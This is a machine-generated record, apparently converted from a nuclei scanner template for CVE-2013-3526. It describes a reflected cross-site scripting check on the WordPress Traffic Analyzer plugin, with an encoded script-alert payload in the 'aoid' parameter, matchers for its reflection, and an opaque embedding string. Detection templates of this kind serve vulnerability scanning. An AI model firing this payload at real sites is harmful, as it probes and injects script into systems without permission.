# Slot: bcbbe01ddc8d55d0
## Domain
security/nuclei/medium

## Invariant
WordPress Plugin Traffic Analyzer - 'aoid' Cross-Site Scripting

## Context
tags: cve2013, cve, packetstorm, wordpress, xss, wp-plugin, wptrafficanalyzer, vuln
cwe: CWE-79
provenance: nuclei-templates/http/cves/2013/CVE-2013-3526.yaml

## Actions
- mimic:http_request method=GET paths=[]
- mimic:http_request method=GET paths=['{{BaseURL}}/wp-content/plugins/trafficanalyzer/js/ta_loaded.js.php?aoid=%3Cscript%3Ealert(document.domain)%3C%2Fscript%3E']

## Gate
- word part=body values=['traffic analy', 'Tags:'] cond=and
- word part=body values=['<script>alert(document.domain)</script>'] cond=or
- word part=header values=['text/html'] cond=or
- status part=body values=[200] cond=or

## Embedding
5t3+7xHuAQ3zCQUJExQB+QYICu0P/Qzq7RAI6fnNCfQE+BgL/AsKIRAF/g38+BYC+AYW9BETE/MVCPMB+v3GJAEa8fr3AfkFCQwSGgT4CPn+BQH2Avj8BiP48OcT8/P5Ce3rf/AA9fsg+tzm/BcB9CDjBen5BgcV/O8UEBsDCxMKFgkF8BEM9An+/Pj3Ef/y+C32HAHf+xvl+OIiFRAGEP33/i37x/0F+e3u+PPz8uwAGwT/+AXsEgz+/vUFHfPq8QsQB/4GD9slDAUE3Qvz6/sG++wD+vMI8hkbCOQF/YfqDQ7s4wL6/hgbIQTmBxcI7fEB/Pz37BD9Ng4O7wcJGNsPAA0B/wboB/7oBfj+7gf+CvUFCxz//ADq8/zyBO8GAArpJvnuLP0EBQLr9PMYCf0LAwAT9QIbBvvt3d8L/pj5EBfx7xfX8/b5EfT1EA0M8v4F7wBCDgH/AxwB7ujxFfQIAv0MDfr3EvD3/fQH/QgTBwP2ARUJ/Oj/AQfwEBPz

## Metadata
- source: marked
- severity: medium
